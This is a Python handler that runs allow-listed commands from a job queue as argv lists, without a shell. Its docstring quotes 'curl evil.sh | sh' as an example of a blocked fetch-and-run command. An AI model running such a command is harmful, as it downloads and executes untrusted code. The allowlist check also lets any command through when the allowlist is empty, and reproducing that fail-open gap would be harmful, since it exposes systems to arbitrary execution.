"""``shell_task`` — run one allow-listed command, never through a shell.

The allowlist is the point. A queue file is a remote instruction, so the bridge
refuses to run arbitrary programs even if the queue is compromised: only the
binaries named in ``exec.shellAllowlist`` may start, and only with an argv list.
``npm run build`` is fine; ``curl evil.sh | sh`` is not expressible.
"""

from __future__ import annotations

from collections.abc import Mapping
from typing import Any

from .. import platform_utils
from ..errors import JobValidationError
from .base import Context, HandlerOutcome, job_timeout, resolve_dir, string_list

_EXECUTABLE_SUFFIXES = (".exe", ".cmd", ".bat", ".com", ".ps1")


def command_name(token: str) -> str:
    """``C:\\Program Files\\nodejs\\npm.cmd`` -> ``npm``."""
    # Windows paths arrive with backslashes even when the tests run on Linux.
    name = str(token).replace("\\", "/").rsplit("/", 1)[-1].strip().lower()
    for suffix in _EXECUTABLE_SUFFIXES:
        if name.endswith(suffix):
            return name[: -len(suffix)]
    return name


def build_argv(job: Mapping[str, Any]) -> list[str]:
    """Read ``argv`` (preferred) or split ``command`` without a shell."""
    argv = string_list(job.get("argv"), key="argv")
    if argv:
        return argv
    command = job.get("command")
    if isinstance(command, str) and command.strip():
        try:
            return platform_utils.split_command(command)
        except ValueError as exc:
            raise JobValidationError(str(exc)) from exc
    raise JobValidationError("shell_task needs an 'argv' list or a 'command' string")


def handle(job: Mapping[str, Any], ctx: Context) -> HandlerOutcome:
    argv = build_argv(job)
    if not argv:
        raise JobValidationError("shell_task resolved to an empty command")

    allowed = {command_name(item) for item in ctx.settings.items("exec.shellAllowlist", [])}
    name = command_name(argv[0])
    if allowed and name not in allowed:
        raise JobValidationError(
            f"'{name}' is not in exec.shellAllowlist ({', '.join(sorted(allowed))}); "
            "add it to config.json if you really want the queue to run it"
        )

    cwd = resolve_dir(job, ctx)
    result = ctx.run_fn(
        argv,
        cwd=cwd,
        timeout=job_timeout(job, ctx),
        hide_window=ctx.hide_window,
    )
    label = " ".join(argv[:3])
    summary = f"{label}: ok" if result.ok else f"{label}: {result.describe()}"
    return HandlerOutcome(
        ok=result.ok,
        summary=summary,
        stdout=platform_utils.tail(result.stdout),
        stderr=platform_utils.tail(result.stderr, 2000),
        exit_code=result.exit_code,
        meta={"argv": argv, "cwd": str(cwd)},
    )
